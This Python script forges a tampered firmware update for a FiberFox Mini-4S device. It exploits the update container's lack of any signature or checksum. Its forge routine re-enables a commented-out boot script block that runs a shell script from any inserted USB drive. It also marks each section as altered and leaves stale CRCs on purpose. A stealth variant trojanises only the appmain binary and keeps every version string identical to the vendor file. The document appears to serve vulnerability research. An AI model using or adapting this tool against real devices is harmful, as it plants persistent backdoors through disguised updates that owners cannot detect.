#!/usr/bin/env python3
"""Forge a tampered FiberFox Mini-4S update container (F9_sw_D19.bin) from the vendor one.

Container layout (verified against "Update v.1.59.zip"):
  0x00  0x38-byte header: 6 x 8-byte version strings + 8-byte machine type ("MINI4S")
  then 6 sections, each:  [u32 total][payload (total-12)][u32 payload_len][8-byte version]
  order: boot.bin (AT91Bootstrap), image.bin (uImage kernel + initramfs), f9chip.bin (FPGA
  bitstream), linuxcom (ELF), appmain (ELF), Default.par.
There is no signature, MAC or checksum anywhere in the container; the only uImage CRCs live
inside image.bin and are never verified by the device.

Python stdlib only.  Usage:
  forge_update.py info   <F9_sw_D19.bin>
  forge_update.py forge  <F9_sw_D19.bin> <out.bin>              variant A: every section changed, versions 9.999
  forge_update.py forge-appmain-only <F9_sw_D19.bin> <out.bin>  variant B: only the appmain payload changed,
                                                                header and all version strings identical to vendor
"""
import sys, struct, hashlib, zlib

NAMES = ['boot.bin', 'image.bin', 'f9chip.bin', 'linuxcom', 'appmain', 'Default.par']
SLOT = {'boot.bin': 0x00, 'image.bin': 0x08, 'appmain': 0x10, 'Default.par': 0x18, 'f9chip.bin': 0x20, 'linuxcom': 0x28}
MARK = b'9.999\0\0\0'          # forged per-section version (string-compared, nothing else)


def parse(b):
    assert len(b) >= 0x38
    hdr = b[:0x38]
    off, secs = 0x38, []
    while off < len(b):
        (total,) = struct.unpack_from('<I', b, off)
        blob = b[off + 4: off + 4 + total]          # payload + [u32 len][8-byte version]
        inner, = struct.unpack_from('<I', blob, total - 12)
        assert inner == total - 12, 'bad section at 0x%x' % off
        secs.append(blob)
        off += 4 + total
    return hdr, secs


def build(hdr, secs):
    out = bytearray(hdr)
    for s in secs:
        out += struct.pack('<I', len(s)) + s
    return bytes(out)


def ver(blob):
    return blob[-8:].rstrip(b'\0').decode()


def uimage_crc(blob):
    """(header_crc_ok, data_crc_ok) of the uImage stored in a section blob."""
    p = blob[:-12]
    hcrc, dcrc, size = struct.unpack_from('>I', p, 4)[0], struct.unpack_from('>I', p, 24)[0], struct.unpack_from('>I', p, 12)[0]
    hh = bytearray(p[:64]); hh[4:8] = b'\0' * 4            # header CRC is computed with hcrc zeroed
    z = zlib.crc32(bytes(hh)) & 0xffffffff
    return (z == hcrc, (zlib.crc32(p[64:64 + size]) & 0xffffffff) == dcrc, '%08x/%08x' % (hcrc, dcrc))


def info(path):
    b = open(path, 'rb').read()
    hdr, secs = parse(b)
    print('file      %s  size=%d  sha256=%s' % (path, len(b), hashlib.sha256(b).hexdigest()))
    for i, n in enumerate(NAMES):
        slot = SLOT[n]
        print('header+0x%02x version %-8s <-> section %d: %-12s version %-8s payload %d bytes' % (slot, hdr[slot:slot + 8].rstrip(b'\0').decode(), i, n, ver(secs[i]), len(secs[i]) - 12))
    print('header+0x30 machine type %r' % hdr[0x30:0x38].rstrip(b'\0').decode())
    for n, s in zip(NAMES, secs):
        line = '  %-12s payload=%9d  version=%-8s sha256=%s' % (n, len(s) - 12, ver(s), hashlib.sha256(s[:-12]).hexdigest())
        if n == 'image.bin':
            ok_h, ok_d, crc = uimage_crc(s)
            line += '  uImage CRC hdr=%s data=%s (%s)' % ('ok' if ok_h else 'BAD', 'ok' if ok_d else 'BAD', crc)
        print(line)


def forge(src, dst, appmain_only=False):
    b = open(src, 'rb').read()
    hdr, secs = parse(b)
    new = []
    # 1) boot.bin - AT91Bootstrap: marker inside its own version banner (same length)
    p = secs[0][:-12]
    old = b'3.4 ( Mon Feb  1 20:21:53 CST 2016 )'
    assert p.count(old) == 1, p.count(old)
    new.append(p.replace(old, b'3.4 ( M0n Feb  1 20:21:53 CST 2016 )'))
    # 2) image.bin - kernel+initramfs: switch on the dormant "execute cmd from u disk shell"
    #    block of the embedded /etc/init.d/rcS (same length: leading '#' -> ' ')
    p = secs[1][:-12]
    lines = [b'#sleep 4', b'#USBDEVICE=/dev/sda1', b'#MOUNTPATH=/media/', b'#SHELLNAME=$MOUNTPATH/usr.sh',
             b'#if [ -e "$USBDEVICE" ];then', b'#\tmount -t vfat $USBDEVICE $MOUNTPATH', b'#\tsh $SHELLNAME', b'#fi']
    for l in lines:
        assert p.count(l) == 1, l
        p = p.replace(l, b' ' + l[1:])
    assert len(p) == len(secs[1]) - 12
    new.append(p)
    # 3) f9chip.bin - FPGA bitstream: flip one byte of the 0xff padding area
    p = bytearray(secs[2][:-12])
    run = p.find(b'\xff' * 64)
    assert run > 0
    p[run + 8] = 0xfe
    new.append(bytes(p))
    # 4) linuxcom - ELF: marker in its source-name string
    p = secs[3][:-12]
    assert p.count(b'linuxcom.c') == 1
    new.append(p.replace(b'linuxcom.c', b'linuxcoM.c'))
    # 5) appmain - ELF: the string the updater prints when it installs appmain
    p = secs[4][:-12]
    assert p.count(b'create appmain\0') == 1
    new.append(p.replace(b'create appmain\0', b'hacked appmain\0'))
    # 6) Default.par - unchanged
    new.append(secs[5][:-12])
    # re-assemble with forged version strings; the uImage CRC fields are left STALE on purpose
    if appmain_only:      # variant B: only the appmain payload is trojanised, header/versions untouched
        nh = hdr
        out_secs = [secs[0], secs[1], secs[2], secs[3], new[4] + secs[4][len(secs[4]) - 12:], secs[5]]
    else:
        out_secs = [payload + struct.pack('<I', len(payload)) + MARK for payload in new]
        nh = MARK * 6 + hdr[0x30:0x38]
    out = build(nh, out_secs)
    open(dst, 'wb').write(out)
    diff = sum(1 for x, y in zip(out, b) if x != y) if len(out) == len(b) else -1
    print('forged %s' % dst)
    print('  size %d (vendor %d), sha256 %s' % (len(out), len(b), hashlib.sha256(out).hexdigest()))
    print('  bytes differing from the vendor file: %s' % diff)
    if appmain_only:
        print('  variant B: header + all version strings identical to the vendor file; only the appmain payload differs')
        print('  appmain  version %s (unchanged)  payload %d -> %d bytes  sha256 %s -> %s' % (
            ver(out_secs[4]), len(secs[4]) - 12, len(out_secs[4]) - 12,
            hashlib.sha256(secs[4][:-12]).hexdigest(), hashlib.sha256(out_secs[4][:-12]).hexdigest()))
        print('  file the updater will write: %s  /tmp/appmain' % hashlib.sha256(out_secs[4]).hexdigest())
        return
    for n, o, s2 in zip(NAMES, secs, out_secs):
        print('  %-12s version %s -> %s  payload %d -> %d bytes  changed=%-5s sha256=%s' % (
            n, ver(o), ver(s2), len(o) - 12, len(s2) - 12, o[:-12] != s2[:-12], hashlib.sha256(s2[:-12]).hexdigest()))
    ok_h, ok_d, crc = uimage_crc(out_secs[1])
    print('  uImage CRCs inside the forged image.bin: header=%s data=%s (stored values %s are stale: not re-stamped)' % (
        'ok' if ok_h else 'MISMATCH', 'ok' if ok_d else 'MISMATCH', crc))
    print('  tampered /etc/init.d/rcS inside the forged kernel initramfs (same length, cpio headers untouched):')
    cpio = new[1].find(b'070701')
    off = cpio
    while off < len(new[1]) and new[1][off:off + 6] == b'070701':
        f = [int(new[1][off + 6 + 8 * i: off + 14 + 8 * i], 16) for i in range(13)]
        nsz, fsz = f[11], f[6]
        name = new[1][off + 110: off + 110 + nsz - 1]
        d = (off + 110 + nsz + 3) & ~3
        if name.lstrip(b'/') == b'etc/init.d/rcS':
            for ln in new[1][d:d + fsz].split(b'\n'):
                if b'USB' in ln or b'MOUNT' in ln or b'SHELL' in ln or ln.startswith(b' fi') or b'if [ -e' in ln:
                    print('    ' + ln.decode())
        off = (d + fsz + 3) & ~3
    print('  expected sha256 of the files the updater will write to /tmp (payload + 12-byte trailer):')
    for n, s2 in zip(NAMES, out_secs):
        print('    %s  /tmp/%s' % (hashlib.sha256(s2).hexdigest(), n))


if __name__ == '__main__':
    if len(sys.argv) == 3 and sys.argv[1] == 'info':
        info(sys.argv[2])
    elif len(sys.argv) == 4 and sys.argv[1] == 'forge':
        forge(sys.argv[2], sys.argv[3])
    elif len(sys.argv) == 4 and sys.argv[1] == 'forge-appmain-only':
        forge(sys.argv[2], sys.argv[3], appmain_only=True)
    else:
        sys.exit(__doc__)
